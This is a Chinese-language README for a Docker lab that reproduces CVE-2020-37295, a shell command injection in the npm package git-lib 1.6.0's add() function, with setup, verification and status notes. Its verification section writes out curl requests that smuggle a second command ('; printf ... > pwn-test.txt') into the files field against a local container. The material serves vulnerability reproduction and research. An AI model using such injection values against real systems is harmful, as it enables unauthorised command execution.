# node-git-lib (git-lib) 1.6.0 —— CVE-2020-37295 复现环境

最小复现镜像（`role=repro`）：Node.js v22 + `git` 2.39 + `/bin/dash`（作为 `/bin/sh`）+ 未打补丁的
**`git-lib@1.6.0`**（npm 包名 `git-lib`，GitHub 仓库 `joeyism/node-git-lib`）。库里
`add(files)` 用 `exec('git add ' + files)` 拼 shell 字符串，`files` 里的分号等元字符会被 `/bin/sh -c`
当作命令分隔符执行。

镜像内 `/app/server.js` 是一个最小演示外壳：把 `gitLib.add(files)` 挂到 `POST /add`
（JSON 体 `{"files": "..."}`），并提供一个只读端点 `GET /note?name=<file>` 用来观察注入命令
写进仓库的文件。详细报告：`REPORT-CVE-2020-37295.md`；扩展检索候选文档：
`docs/CVE-2020-37295-nvd-candidates.md`（本轮检索无候选，`selected=0`）。

## 镜像与 tar

- 镜像：`node-git-lib:1.6.0`（digest `sha256:54dfb75639cd65302205d503876c8e845a63d056d793e327e1b3c87e16d3d234`）
- 外部 tar：交付在交付目录之外的 `/home/wsl/chat/docker_tar/`（文件名以 `*.tar` 自发现；
  `sha256` / 字节数以 `MANIFEST.json` 的 `tar_sha256` / `tar_bytes` 为准）
- 校验与导入：

```bash
# 在外部 tar 目录里自发现并比对 MANIFEST 的 tar_sha256 / tar_bytes
sha256sum /home/wsl/chat/docker_tar/*node-git-lib*.tar
docker load -i /home/wsl/chat/docker_tar/*node-git-lib*.tar
docker images | grep node-git-lib        # 应见 node-git-lib:1.6.0（及同名 digest 的带前缀标签）
```

## 镜像瘦身审计摘要

- profile：`repro-rebuild`（允许重建瘦身）
- before_bytes：343024448（单阶段构建：`node:22-slim` 底座 + git + `npm install git-lib@1.6.0`，
  保留 npm/corepack/node 头文件、npm 缓存、以及 git-lib 的 test/coverage/README）
- after_bytes：135804122（多阶段 + `scratch` 运行时：build 阶段从固定 tarball 离线装配
  `node_modules`，运行时只带 `node` 二进制、`git`、`/bin/dash` 及其共享库）
- methods：`multi-stage-build`、`scratch-runtime-base`、`offline-tarball-deps`、
  `prune-node-modules-tests-docs`、`drop-npm-corepack-node-headers`、`copy-chown-no-extra-layer`
- 瘦身后已在最终镜像（同一 digest）上重跑 `repro-verify.sh`，`slimming.verified_digest` = 镜像 digest

## 启动

```bash
# 固定宿主端口（只绑 127.0.0.1）：
docker run -d --name ngl-37295-env -p 127.0.0.1:27941:8080 node-git-lib:1.6.0
docker port ngl-37295-env

# 或者用随机端口（-P 每次重新分配宿主端口，必须现查）：
docker run -itdP --name ngl-37295 node-git-lib:1.6.0
docker port ngl-37295 8080/tcp
```

- 容器内 `8080` = HTTP 演示服务（`/app/server.js`），进程 cwd 为 `/app/repo`（已 `git init` 且有
  一次初始提交的仓库：`README.md`、`note.txt`）
- 端点：`GET /healthz`、`GET /`、`GET /notes`、`GET /note?name=<file>`、
  `POST /add`（body `{"files": "..."}` → `gitLib.add(files)`）
- 无默认凭据（服务本身没有认证）；无需任何特权：不使用 `--privileged` / `--cap-add` / `--device` /
  `--network host`
- 运行用户 `USER 1000:1000`；容器内无 npm、无 shell 附加工具（`/bin/sh` 只用于 `child_process.exec`）
- **`-P` 会把端口发布到宿主所有接口**：本镜像仅为漏洞复现用途，服务无认证且可被利用执行命令，
  严禁暴露到公网或不可信网络；本地复现请用 `-p 127.0.0.1:<端口>:8080`

## 一键验证

```bash
cd /home/wsl/chat/node-git-lib_1.6.0
KIT=/home/wsl/yixuan_skills/vul/kit
P=$(docker port ngl-37295-env 8080/tcp | head -1 | sed 's/.*://')   # 若用 -p 127.0.0.1:27941:8080 则 P=27941

# 1) 服务身份
curl -s --noproxy '*' http://127.0.0.1:$P/healthz        # ok git-lib 1.6.0 pid=<N>

# 2) 对照：证明文件不存在，正常 add 成功
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' "http://127.0.0.1:$P/note?name=pwn-test.txt"   # 404
curl -s --noproxy '*' -X POST -H 'Content-Type: application/json' \
     -d '{"files":"note.txt"}' http://127.0.0.1:$P/add                                               # {"ok":true,...}

# 3) 触发命令注入：分号后的 printf 作为独立 OS 命令执行
curl -s --noproxy '*' -X POST -H 'Content-Type: application/json' \
     -d '{"files":"note.txt; printf %s HELLO > pwn-test.txt"}' http://127.0.0.1:$P/add
curl -s --noproxy '*' "http://127.0.0.1:$P/note?name=pwn-test.txt"                                   # content=HELLO

# 4) 严格验证（抓包 + nonce 绑定 + 回写 MANIFEST）
bash "$KIT/scripts/repro-verify.sh" poc/cve-2020-37295.py --target 127.0.0.1:$P \
     --cve CVE-2020-37295 --capture-port $P --update-manifest
```

## 已知现象

- PoC 在第一个请求前 `sleep(1.2)`：本机 `capture-pcap.sh start` 之后立刻发请求会抓到 0 帧
  （`dumpcap` 还没武装好），这是抓包工具的启动竞态，不是漏洞现象；单独手工抓包时建议 start 后等 1 秒。
- `POST /add` 的响应 `{"ok":true}` 只表示 `git add` 成功；**注入是否成功要看被注入命令写的文件**
  （`GET /note?name=pwn-<nonce>.txt` 的内容），不能只看 HTTP 200。
- 演示服务只允许 `GET /note` 读取仓库**顶层**文件名（`..`、`.git`、子目录被拒绝），这是外壳自身的
  限制，与本漏洞无关。
- 仓库在镜像内可写（`/app/repo` 归 uid 1000）；反复复跑会在 `/app/repo` 留下
  `pwn-<nonce>.txt`，重建容器即可恢复干净状态。

## 本环境不展示什么（边界）

- 只证明 **`git-lib@1.6.0` 的 `add(files)` 存在 shell 命令注入**；不证明任何具体业务应用会把用户输入
  传给 `add()`（各应用的鉴权/参数来源不同）。
- 未覆盖 `git-lib` 同文件里的其它拼接点（`commit` / `revert` / `checkout` / `newBranch` /
  `deleteBranch`）。
- 镜像内 Node.js 为 v22，`git-lib` 发布于 2015 年；注入机理与 Node 版本无关（`exec` 始终走 shell），
  但只在 Node 22 上实测。
- `git-lib` 在 npm 上没有修复版本（最新即 1.6.0），因此没有「打补丁前后」对照，对照用的是无 shell
  元字符的正常输入。
- 扩展检索（NVD/CVE.org）本轮没有找到可复现的同产品候选（`selected=0`），因此本项目只有种子一条
  CVE；详见 `docs/CVE-2020-37295-nvd-candidates.md`。

## 漏洞状态

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2020-37295 | PASS | 75 | evidence/CVE-2020-37295.pcap | poc/cve-2020-37295.py | REPORT-CVE-2020-37295.md | git-lib 1.6.0 add() shell injection: POST /add {"files":"note.txt; printf %s '<nonce>' > pwn-RV-c1b736ad606805c470ccfe7a.txt"} -> /note?name=pwn-RV-c1b736ad606805c470ccfe7a.txt HTTP 200 content==nonce; controls: /healthz=git-lib 1.6.0, proof file 404 before trigger, safe add note.txt ok=true left proof absent; nonce=RV-c1b736ad606805c470ccfe7a |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
